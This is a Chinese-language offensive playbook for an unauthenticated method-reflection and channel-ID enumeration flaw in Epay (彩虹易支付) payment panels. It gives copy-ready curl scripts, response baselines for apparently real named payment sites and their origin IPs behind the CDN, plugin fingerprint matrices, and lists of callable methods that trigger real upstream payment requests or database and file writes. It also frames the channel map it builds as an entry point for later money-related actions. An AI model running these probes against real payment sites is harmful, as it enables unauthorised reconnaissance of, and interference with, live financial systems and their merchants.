# 彩虹易支付(Epay) /pay/{func}/{pre_channel.id}/ 零鉴权插件分发 + 通道主键枚举

实测实例：pay.bei-bei.shop / pay.bei-bei.com（task#220 / task#221）、pay.clygen.com（task#211、task#218 / finding 3136）、fe.i6ls.com（task#217 / finding 3202）
源码依据：maajiko-Epay 系 upstream 的 pay.php + includes/lib/Plugin.php + includes/lib/Channel.php + plugins/*（离线树约 63 插件 / 151 php）

## 0. 一句话
`GET /pay/<func>/<数字>/` 全程零 Cookie / 零 Token / 零签名：第二段被原样当作插件类的 public static 方法名反射调用，第三段先当订单号查、查不到再当 `pre_channel.id` 查通道。于是「插件方法不存在」vs「该订单号不存在」两档 = 匿名通道主键存在性 oracle。func 命中需实参方法时：上游原版抛 ArgumentCountError → HTTP 500 空正文（函数体零执行，零写库零出站，可直接当插件指纹）；二次开发在分发层加方法白名单的实例 → 200「支付插件方法<func>不支持调用」，同样零副作用，两档文案差也能收敛插件身份。

**最强判据（task#217 新增）**：同一 func 下，把「线上真实 19 位 trade_no」与「小整数 id」各打一发，若两者响应**逐字节相同（同 size 同 md5）**，则第三段的「真实单号」与「通道主键」在回落分支上等价 ⇒ 该 id 即真实单所属通道的 pre_channel 主键，且其绑定插件就是 func。这比二值存在性多证明两件事：回落通道分支确实走通（不是只查了订单表），以及给出了 id→插件类型的映射。

**零参真执行档（task#220 新增，finding 3786）**：当 func 是插件里的**零参 public static 方法**（如 `ok()`、`alipayjs()`）时，方法体会真实执行并走到业务分支判定，回包里出现该插件的业务文案 —— 这是「从指纹升级为可利用执行点」的直接证据（既非「方法不存在」也非 500）。而**资金面（转账/退款/关单/余额）在原理级不通**：这些方法在全库 63 插件里的零参定义数均为 0（必填形参 → ArgumentCountError），且带下划线的方法名被分发正则 `^(.[a-zA-Z0-9]+)/` 挡在分发层之前。详见 §13/§14。

## 1. 前置条件
- 目标为 Epay / 彩虹易支付系 PHP 支付面板，根目录 `/pay/` 路由放行（nginx：`rewrite ^/pay/(.*)$ /pay.php?s=$1 last;`）。
- 零账号 / 零 Cookie / 零 Authorization / 零 Referer / 零签名。
- 第三段是 `pre_channel.id`（小整数主键），不是订单号；**必须纯数字**，非纯数字一律落「URL参数不符合规范」（1830B 档，先于 func 分发与通道查询）。
- 直连：`curl -sk --noproxy '*' --path-as-is`；桌面 Chrome UA；串行 ≥2s；只点值抽样（≤50 发/入口、≤5 分钟），禁止区间枚举。
- 前面挂 EdgeOne / Cloudflare 时先确认 CDN 是否改写响应：同一请求分别经 CDN 与 `--resolve <host>:443:<源站IP>` 直连，size/md5 一致则可正常走 CDN（fe.i6ls.com 属此型）；不一致（CF 注入 `__CF$cv$params`）则全批必须直连源站，判据改用「size + 文案」不用 md5。
- 先标该站自定义 404 基线：本族常把未部署路径返回 200 + 定制页，不能只看状态码。

## 2. 源码机理
```
nginx.txt : rewrite ^/pay/(.*)$ /pay.php?s=$1 last;
pay.php   : $s=$_GET['s']; $result=\lib\Plugin::loadForPay($s); catch(Exception) → sysmsg($e->getMessage())
Plugin.php:39-51  preg '/^(.[a-zA-Z0-9]+)\/([0-9]+)\/$/' → $func / $trade_no
                  $channel = \lib\Channel::get($trade_no, $userrow['channelinfo']);
                  if(!$channel) throw new Exception('该订单号不存在，请返回来源地重新发起请求！');
Channel.php:6-9   SELECT * FROM pre_channel WHERE id='$id' LIMIT 1
Plugin.php:167-175  include PLUGIN_ROOT.$plugin.'/'.$plugin.'_plugin.php';
                  if (class_exists($classname,false) && method_exists($classname,$func))
                      return $classname::$func();      // 上游原版：无白名单、无参数、无鉴权
                  else throw new Exception('插件方法不存在:'.$func);
```
三条独立缺陷：
1. func 无白名单（上游原版）：任意 public static 方法名被反射调用。
2. trade_no 被当 pre_channel.id：订单查不到不报错，转而按主键查通道 ⇒ 无订单上下文也能进插件。
3. pay.php 只 catch(Exception)：ArgumentCountError 属 Error ⇒ 冒泡成 500 空正文 ⇒ 反成「方法存在且需实参」判据。

## 2.5 60 秒最小复现（换目标照抄）
```bash
H='https://<pay-host>'
U='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# 0) 负控：func 合法 + 通道不存在
curl -sk --noproxy '*' --path-as-is -A "$U" "$H/pay/zzzz/999999/" | grep -o '该订单号不存在\|支付插件方法不存在[^<]*\|不支持调用'
# 1) 点值抽样 5 个小整数（禁止区间枚举）
for id in 1 2 5 6 999999; do
  printf 'id=%-7s ' "$id"
  curl -sk --noproxy '*' --path-as-is -A "$U" -o /tmp/r -w '%{http_code} %{size_download}B ' "$H/pay/alipaymini/$id/"
  grep -o '支付插件方法不存在[^<]*\|支付插件方法[^<]*不支持调用\|该订单号不存在\|auth_code不能为空' /tmp/r | head -1
done
# 2) 正控（手里有一个真实单号时做）：与上面某 id 同 size 同 md5 即坐实 id→插件映射
curl -sk --noproxy '*' --path-as-is -A "$U" -w '\n%{http_code} %{size_download}B\n' "$H/pay/alipaymini/<真实19位trade_no>/"
```
三分判读：`该订单号不存在…` = 该 id 未配置通道；`支付插件方法不存在:<func>` = 该 id 通道存在但绑的不是这个插件；业务体/上游文案回吐（如 41B `{"code":-1,"msg":"auth_code不能为空"}`）= 该 id 通道就是这个插件且方法已执行。全批同档 = 路由未生效，先查 §11。

## 3. 判据档位（通用）
```bash
H='https://<pay-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(--noproxy '*' -sk -m 25 --path-as-is -A "$UA" -o /tmp/o -w '\n[HTTP %{http_code} | %{size_download}B]\n')

curl "${C[@]}" "$H/pay/zzzz/1/"        # 档1 func 不存在：200，「插件方法不存在:zzzz」（func 原样回显）
curl "${C[@]}" "$H/pay/zzzz/999999/"   # 档2 通道不存在：200，「该订单号不存在，请返回来源地重新发起请求！」
curl "${C[@]}" "$H/pay/ok/1/"          # 档3 零参方法真执行：200，<title>支付结果</title>「支付成功」
curl "${C[@]}" "$H/pay/ecny/1/"        # 档4 会真发上游：上游错误文案回吐（需授权）
curl "${C[@]}" "$H/pay/close/1/"       # 档5 需实参方法零参调用：上游原版 → 500 / 0B（md5 68b329da9893）
```
判读：档1 vs 档2 的分叉证明「先查订单、查不到再查 pre_channel.id」；id 命中回「方法不存在」、未命中回「订单号不存在」⇒ 字节数/文案差就是匿名通道存在性 oracle。档5 见 §7。

## 4. 实例字节基线（不要跨实例套长度）
### pay.bei-bei.shop / pay.bei-bei.com
- 404 基线：需自标（本族未部署路径常 200 定制页）
- 档1：200 / 3422B「插件方法不存在:zzzz」
- 档2：200 / 3459B「该订单号不存在…」
- 档5：500 / 0B / md5 68b329da9893
- 实测 pre_channel.id 全集 = {1,3,4,6}；id=2/5/1000/999999 不存在

### pay.clygen.com（Cloudflare 前置，源站 209.236.112.246）
| 档 | 请求 | 响应 |
|---|---|---|
| A 自定义 404 | 任意未部署路径 | 200 / 2020B / md5 8fe110… |
| B 参数格式 | /pay/wxpay/SUB…/（第三段非纯数字） | 200 / 1830B / md5 1a2091ee…「URL参数不符合规范」 |
| C func 不存在 | /pay/nosuchfunc/1/ | 200 / 1844B / md5 f89dd49e5f8f「支付插件方法不存在:nosuchfunc」（长度随 func 字符串变化，判 md5+文案） |
| D 通道不存在 | /pay/ok/4/ | 200 / 1869B / md5 4bf8a9a717e3「该订单号不存在…」 |
| E 零参执行 | /pay/ok/1/ | 200 / 1092B / md5 60dc3f9b0e09 title=支付结果「支付成功」 |
- 唯一变量第三段 1→4，业务页翻转为不存在页 ⇒ 第三段即 pre_channel.id。
- task#218 实测 id=1/2/3 存在、4/5/6 不存在。

### fe.i6ls.com（Tencent EdgeOne 前置，源站 81.71.88.37；task#217 / finding 3202）
| 档 | 请求 | 响应 |
|---|---|---|
| B 负控·通道不存在 | /pay/alipaymini/2099123123595999999/ | 200 / 1869B「该订单号不存在，请返回来源地重新发起请求！」 |
| C 真实单号 | /pay/alipaymini/2026111208103471884/ | 200 / 41B `{"code":-1,"msg":"auth_code不能为空"}` |
| D id=5 | /pay/alipaymini/5/ | 200 / 41B，**与 C 逐字节相同（同 md5）** |
| E id=6 | /pay/alipaymini/6/ | 200 / 1844B「支付插件方法不存在:alipaymini」 |
| F 白名单拒绝 | /pay/close/6/ | 200 / 1844B「支付插件方法close不支持调用」 |
| G 未定义方法 | /pay/addOrder/6/ | 200 / 1842B「支付插件方法不存在:addOrder」 |
| H 负控·func 合法但通道不存在 | /pay/close/99/ | 200 / 1869B「该订单号不存在…」 |
- 实配 pre_channel 全集 = {5, 6}；1..4、7..15 共 13 发全落 1869B 不存在档（非 1..N 满排）。
- **C 与 D 同字节**是本实例最有价值的一发：唯一变量是第三段（19 位真实单 vs 单字符 5），响应完全一致 ⇒ 订单存在时与通道回落时走到的是同一个插件执行点，id=5 的绑定插件就是 alipaymini。
- CDN 干扰排除：经 EdgeOne 与 `--resolve fe.i6ls.com:443:81.71.88.37` 直连源站响应逐字节同 md5 ⇒ 本实例 CDN 不改写，可正常走域名（与 CF 注入型不同）。
- 该实例分发层有方法白名单（同 clygen 型，200 而非 500），由 F/G 两档坐实：`不支持调用` = 插件定义此方法但被分发层拒绝；`方法不存在` = 插件未定义。
- id→插件映射一法：固定 func 为一个具体插件方法名（如 alipaymini），对每个 id 只打一发——41B 业务体 = 该 id 通道绑定的插件就是此 func；1844B「方法不存在:<func>」= 通道存在但绑别的插件；1869B = 该 id 未配置。三档互斥，一发定一个 id。

## 5. 实例差异：分发层方法白名单 →「不支持调用」档
```
GET /pay/close/1/  → 200 / 1844B / md5 4e8ac99068af「支付插件方法close不支持调用」      （pay.clygen.com）
GET /pay/close/3/  → 200 / 1839B / md5 d585e843ace6「支付插件方法不存在:close」
GET /pay/close/6/  → 200 / 1844B「支付插件方法close不支持调用」                        （fe.i6ls.com，task#217）
GET /pay/addOrder/6/ → 200 / 1842B「支付插件方法不存在:addOrder」                       （fe.i6ls.com，task#217）
```
- 「不支持调用」在上游源码 grep 零命中 ⇒ 该实例二次开发在分发层加了方法白名单。
- 该档 200 而非 500，函数体零执行（只是白名单拒绝），零写库零出站 ⇒ 与 §7 的 500 档等价，可用于插件指纹：`不支持调用` = 该插件定义了此方法；`方法不存在` = 未定义。
- **复用注意**：遇到 200+「不支持调用」不要判成入口失效；遇到 500/0B 也不要直接套白名单站判据，先各打一发确认实例属于哪一型。两档若同时出现，说明白名单是「按插件名/方法名」而非全局常量表，需按 id 逐个标定。

## 6. 实例差异：PHP warning 原样回吐档（pay.clygen.com，task#218）
```
GET /pay/submit/1/ → 200 / 1836B / md5 761f9852fe22
<div class="error-content">Undefined array key "trade_no"</div>
```
- 未捕获的 PHP 警告被站点提示页原样渲染，泄露服务端数组键名与执行位置；上游源码该路径无此键 ⇒ 属二次开发引入的内部信息泄露（info-expose 面）。
- 说明该实例 display_errors 打开、warning 不致命；此档下方法体**已部分执行**，不能当「零副作用」探针，`submit` 不要再用于指纹。

## 7. 零副作用插件指纹（500 空正文档，上游原版实例）
- method_exists 为真且方法声明必填形参 → PHP 在进函数体前抛 ArgumentCountError（Error 子类），pay.php 的 catch(Exception) 接不住 → 500 / 0B，函数体一行未执行。
- 判据：500/0B = 该插件定义此方法（req>=1）；200 +「插件方法不存在:<fn>」= 未定义；200 其他 = 零参方法真执行了，立刻停手。
- 三探针必须配 200 对照（同 id 打已知不存在的 func），否则无法排除「站点崩了」。
- 探针选 req>=1 确定的方法：close / transfer / refund / addOrder / submit；**不要**用 ok/ecny/alipay/wxpay（零参会真执行，ecny 会打上游）。
- 方法存在性矩阵（离线从 plugins/*/{plugin}_plugin.php 的 `public static function <name>(` 生成）：
```
close    命中集 = {alipayg, douyinpay, huifu, qqpay, wxpay, wxpayn, wxpayng, wxpaynp, wxpaysl}
addOrder 命中集 = {adapay, allinpay, baofu, fubei, fuiou, fuiou2, fuiou3, hlpay, huifu, huolian,
                   jeepay, lakalamoss, leshua, ltzf, passpay, sandpay, shengpay, xunhupay}
阴性集          = {alipay, alipayd, alipaysl}
交集 − 阴性集   = {huifu}      ← 最省事一发：/pay/ecny/1/ 命中即坐实 huifu（ecny 全库仅 huifu 定义）
```
- bei-bei 实测：id=1/3/4 → close✓ transfer✗ refund✓ → 8 候选；id=6 → close✗ transfer✗ refund✓ → 30 候选。

## 8. notify 面（回调强度，pay.clygen.com task#218）
```
GET  /pay/notify/1/?trade_status=TRADE_SUCCESS&out_trade_no=1&total_amount=1
POST /pay/notify/1/  (application/x-www-form-urlencoded,
     trade_status=TRADE_SUCCESS&out_trade_no=1&total_amount=1&trade_no=…&buyer_id=…)
→ 两者均 200 / 4B / md5 e11185b6e35c  "fail"
```
- GET 与 POST 同 md5 ⇒ 同一验签前置分支；无 sign 的伪造 TRADE_SUCCESS 恒拒，未进入 processNotify、未写任何订单状态。回调面强度足够，不要把它当写面。

## 9. 影响与边界
- 成立：零凭据枚举全部在用 pre_channel 主键；反射调用插件全部零实参 public static 方法；零参下单方法（ecny/alipay/wxpay/scanpay/quickpay）会以该通道商户身份向真实上游发带签名请求（bei-bei 实测对 api.huifu.com 触发过一发）。
- 成立：500/0B 与「不支持调用」两档都是零副作用插件指纹。
- 成立（task#217）：真实单号与通道 id 同字节 ⇒ 可直接把「线上真实单」与「配置通道主键」对应起来，产出 id→插件类型的通道地图（fe.i6ls.com：{5:alipaymini, 6:其他插件}），该地图是后续资金面动作（选通道、造单、复算限额）的入口。
- 不成立/不要声称：需实参方法不能当写面（函数体零执行）；不泄露订单数据；未回显 appid/appsecret/appkey（clygen task#218 全 21 发 grep 零命中）；未获得商户密钥。
- 定级 medium：零鉴权方法面 + 通道面暴露 + 可触发真实上游下单 + 可指纹到插件。

## 10. 证伪条件
- `/pay/ecny/1/` 与 `/pay/zzzz/1/` 同档（都「订单号不存在」）⇒ 通道 id=1 不存在，通道枚举 + 上游下单结论不成立。
- 指纹档：`/pay/close/1/` 若回 200 +「插件方法不存在:close」⇒ 该插件不定义 close，矩阵该行不成立（在 500 型实例上则应回 500/0B）。
- 真实单号与某 id 不同字节 ⇒ 该 id 不是该真实单所属通道（不要据此宣称映射成立）。

## 11. 常见假阴性 / 坑
1. 走代理：Epay 系经 mitm/平台代理常 TLS EOF 或响应被改写 ⇒ 必须 `--noproxy '*'` + `--path-as-is`。
2. 把第三段当 trade_no：填 19 位订单号会落别的分支，得出「无差异」假结论；第三段是既可为 trade_no 也可为 pre_channel.id 的回落字段。反过来，手里有真实单号时**一定要用它做正控**，否则只剩二值 oracle，拿不到 id→插件映射。
3. 只看状态码：本族未部署路径常 200 ⇒ 先标 404 基线，再用字节数 + 文案双判。
4. 只看大小：func 名长度会影响回显页长度（1844 vs 1845）；Cloudflare 注入 __CF$cv$params 会让 md5 不稳。判据以「状态码 + 关键文案 + 同批对照」为准；500 空正文例外（md5 恒 68b329da9893）。
5. 只测一个方法名：必须同时拿到档1/档2/档3 三类样本，否则无法排除全站兜底页。
6. 500 被 CDN/WAF 吞成 502/空响应：先确认响应来自 PHP，再换方法名重复；所有 method 都 500 = WAF 或 PHP-FPM 挂了，不是指纹。
7. 与 `/pay/pay/{trade_no}/` 混淆：那条第二段是插件名 pay，回「支付插件方法不存在:pay」属另一实现。
8. 白名单实例把 500 档换成「不支持调用」200 档：不要把 200 当「方法不存在」，也不要把 500 档判据套到白名单站上。
9. EdgeOne 实例（fe.i6ls.com）CDN 与源站同字节，可用域名直打；但不要因此默认所有 CDN 都不改写——CF 实例必须先做双通道一致性对照。
10. 预算：≤50 发/入口、只点值抽样、禁止区间枚举。

## 12. 实例一览
| 实例 | 任务 | 关键判据 |
|---|---|---|
| pay.bei-bei.shop | task#220 / finding 3051、3104 | 3422B/3459B 双档；500/0B 指纹档；pre_channel={1,3,4,6} |
| pay.bei-bei.com | task#221 / finding 2961 | 同源同形第二 vhost，两域共用同一 pre_order 库 |
| pay.clygen.com | task#211 / finding 3092 | 多出 1830B「URL参数不符合规范」格式档 |
| pay.clygen.com | task#218 / finding 3136 | 「不支持调用」白名单档（1844B vs 1839B）；submit 回吐 Undefined array key "trade_no"（1836B）；notify 4B fail；id={1,2,3} |
| fe.i6ls.com | task#217 / finding 3202 | 41B/1844B/1869B 三档；真实单号与 id=5 同字节同 md5；白名单型（close 不支持 / addOrder 不存在）；id={5,6} |
| pay.bei-bei.com | task#220 / finding 3786 | 另一套模板（2310B/2345B/2202B/2324B）；id∈{1,3,4} 同插件、id=6 异插件；alipayjs 零参真执行业务分支；见 §13 |

---

## 13. 补充实例：pay.bei-bei.com 另一套模板 + 零参业务真执行（task#220 / finding 3786）
同一母域下 `.com` 这台的页面模板与 `.shop` 不同（体长整体偏小），**不要跨实例套字节数**，但四档语义一致：

| 档 | 请求 | 响应 |
|---|---|---|
| 404 基线 | GET /zzz_nonexistent_path_9137/ | 404 / 548B（nginx 原生） |
| 档1 func 不存在 | GET /pay/zzzzzz/1/ | 200 / 2310B「插件方法不存在:zzzzzz」 |
| 档2 通道不存在 | GET /pay/zzzzzz/999999/ | 200 / 2345B「该订单号不存在，请返回来源地重新发起请求！」 |
| 档3 零参真执行 | GET /pay/ok/1/ | 200 / 2202B / md5 3222aaff「支付成功」；/pay/ok/3/、/4/ 逐字节相同 |
| 档3' 同 id、插件未定义该方法 | GET /pay/ok/6/ | 200 / 2306B「插件方法不存在:ok」 |
| 档5 需实参 | GET /pay/close/1/ (3/4 同) | 500 / 0B / md5 d41d8cd9（ArgumentCountError 未被 catch） |
| 档5' | GET /pay/close/6/ | 200 / 2309B「插件方法不存在:close」 |
| 档7 零参真执行业务分支 | GET /pay/alipayjs/1/ (3/4 同) | 200 / 2324B / md5 0ad25f9b，正文「未配置支付宝网页快捷登录通道」 |
| 档8 下划线方法被正则挡 | GET /pay/balance_query/1/ | 200 / 2306B「URL参数不符合规范」（transfer_query / transfer_proof 同 2306B） |

**档7 是本实例最有价值的一发**：既不是「方法不存在」也不是 500，而是方法体内的业务分支判定（读配置 → 未配置则提示）⇒ 零鉴权反射**真实执行了插件业务逻辑**，把「入口指纹」升级为「可利用执行点」。判断成本极低、零副作用。

**插件身份收敛法（同 id 多维探针）**：对 id=1/3/4 同时打 ok / close / refund / alipayjs / transfer：
- `ok` → 200 业务页、`close` → 500/0B、`refund` → 500/0B、`alipayjs` → 200 业务文案、`transfer` → 200「方法不存在」
⇒ 该通道插件同时定义 ok/close/refund/alipayjs 且不定义 transfer；alipay/alipayd/alipaysl 都定义 transfer 被排除，wxpay 系无 alipayjs 被排除。用「唯一方法名」再打一发即可定插件（见 §14 映射表）。
- 注意 `transfer` 缺失不能推「不能转账」——见 §14 F1：转账类方法全是必填形参，本来也执行不到。

## 14. 两条原理级否证（资金面不通，别再在这条线上刷量）

### F1 · arity：六类资金方法全库零参定义为 0
对离线源码树 63 插件 / 899 个 public static 方法（其中 762 个零参）做 `public static function <name>(` 括号内容统计：
```
close          定义 12 处，零参 0
refund         定义 59 处，零参 0
transfer       定义 15 处，零参 0
balance_query   定义 9 处，零参 0
transfer_query 定义 14 处，零参 0
transfer_proof  定义 5 处，零参 0
```
⇒ 转账 / 退款 / 关单 / 余额查询 / 转账查询 / 转账凭证**六类面经此路径到不了函数体**（一律 ArgumentCountError → 500/0B）。`/pay/{func}/{id}/` 只能执行零参方法，不能作为资金写面。这条否证与实例无关，属产品级机理。

### F2 · 正则：带下划线的方法名在分发层之前就被挡
`Plugin.php:39` 的 `preg_match('/^(.[a-zA-Z0-9]+)\/([0-9]+)\/$/', $s)` 中 func 段字符集只有 `[a-zA-Z0-9]`。
线上验证：`/pay/balance_query/1/` → 200 / 2306B「URL参数不符合规范」；`/pay/transfer_query/1/`、`/pay/transfer_proof/1/` 同样 2306B。
⇒ `balance_query`、`transfer_query`、`transfer_proof`、`refund_combine`、`close_combine`、`get_unionpay_userid`、`notify_old` 等全部不可达。遇到「URL参数不符合规范」不要判成路由失效，是**方法名不合法**。

### F3 · $islogin 消费者恒 null
全库只有两个插件方法消费 `$islogin`：`fubei/wxconfig`（fubei_plugin.php:310-312）、`shengpay/wxconfig`（shengpay_plugin.php:546-548），两者都是 `if(!$islogin) exit('Access Denied');` 之后才读 `$_POST['sub_appid']` / `['jsapi_path']` 外呼上游。而 `includes/member.php` 中 `$islogin` 只在 `admin_token` 校验通过时置 1 ⇒ 零 Cookie 恒为 null，调度到也只是立刻 exit，零出站。

## 15. 离线枚举产物：63 插件 / 899 方法 / 零参分类（task#220）
离线脚本四件套（放同目录照抄可复跑）：`enum_methods.py`（扫 `plugins/*/*_plugin.php` 抓 public static 方法名）、`classify.py`（按方法体关键词分类：外呼 HTTP / 写库 / 写文件 / $islogin）、`arity.py`（解析形参个数）、`ssrf_scan.py`。
- 零参 762 个，分类：
  - **零参 + 外呼 HTTP（非转账）19 个**：alipay/qrcodepc、alipayd/qrcodepc、alipaysl/qrcodepc、alipayhk/submitpc、bepusdt/return、fuiou/mapi、heepay/wxminipay、heepay/wxwappay、helipay/mapi、jeepay/mapi、kuaiqian/wxminipay、leshua/mapi、ltzf/mapi、ltzf/alipay、paypal/webhook、xorpay/mapi、zhangyishou/wxpay、zyu/qrcode
  - **零参 + 写库 9 个**：alipayd/appgw、alipaysl/appgw、dinpay/mapi、dinpay/transfernotify、helipay/mapi、helipay/settlenotify、helipay/tradenotify、hnapay/quickpay、yinyingtong/quickpay
  - **零参 + 写文件 10 个**：adapay/notify、fuiou/notify、fuiou2/notify、hnapay/notify、hnapay/notifys、lakala/notify、lakala/cashiernotify、sandpay/mapi、sandpay/notify、suixingpay/notify
  - **$islogin 消费者 2 个**：见 §14 F3
- **21 个「全库唯一定义」的方法名可一发定插件**：ecny→huifu、wxapplet→suixingpay、pagepay→alipayrp、cashier/cashierquery/cashiernotify→lakala、agreement/alipayh5→hnapay、alipayapp→chinaums、cancel→paypal、fastpay→sandpay、refundquery→easypay、signnotify→alipay、sharingnotify→shengpay、tradenotify→helipay、cashnotify→heepay、dividenotify→yeepay、mchrisknotify→wxpaynp、notify_old→yinyingtong、unionpayjs→huifu、wappay→alipayhk。
- 零参 + 写库 / 写文件那 19 个是**回调类方法**（notify/mapi/settlenotify 等）：真正被 `/pay/{func}/` 直接调用时，它们按「回调入参」处理（缺 POST 参数），多数落业务错误分支。要用它们造写入必须同时知道回调字段契约；不要把「方法零参可执行」等同于「可任意写库」。实测 bei-bei 三域均未见由此产生的落库痕迹。

## 16. 复用到新目标的最省事路径
1. `/pay/zzzz/1/` + `/pay/zzzz/999999/` 两发 → 标定「方法不存在」/「订单号不存在」两档字节与文案（先确认 `/pay/` 路由生效）。
2. `/pay/ok/1/` → 回业务页 = 通道 1 在且插件有零参 ok()；回 500/0B = 有 ok() 但需实参（罕见）；回「方法不存在」= 通道 1 在但插件不是它。**一发同时验证「路由 + 通道 + 方法」三件事。**
3. `/pay/close/1/` → 500/0B = 定义 close（指纹，零副作用）；200「不支持调用」= 白名单型实例。
4. `/pay/alipayjs/1/` → 200 业务文案 = 零参真执行业务分支（最强证据，零副作用）。这是拿「可利用执行点」证据的首选，比 ok() 更干净（ok() 会渲染「支付成功」页，容易被误读成订单状态）。
5. 有真实 trade_no 时补一发同 func 对照，拿 id→插件映射。
6. **不要**再对 `transfer/refund/balance_query` 系列刷量 —— §14 F1/F2 已原理级否证。